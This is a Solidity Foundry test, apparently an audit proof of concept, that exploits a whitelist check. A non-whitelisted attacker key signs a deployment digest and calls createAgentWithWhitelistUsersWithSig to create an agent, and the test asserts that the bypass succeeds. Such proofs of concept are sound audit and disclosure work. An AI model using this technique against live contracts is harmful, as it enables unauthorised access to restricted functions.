// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_256_L15_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        uint256 pk = 0xA11CE;
        address attacker = vm.addr(pk);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);

        bytes32 pid = keccak256("whitelist-bypass-test");
        string memory proposal = "proposal";
        string memory serverURL = "server";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithWhitelistUsersWithSig(bytes32,string,address,string,uint256,bytes)",
            pid,
            proposal,
            address(0),
            serverURL,
            1,
            sig
        );

        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");
    }
}
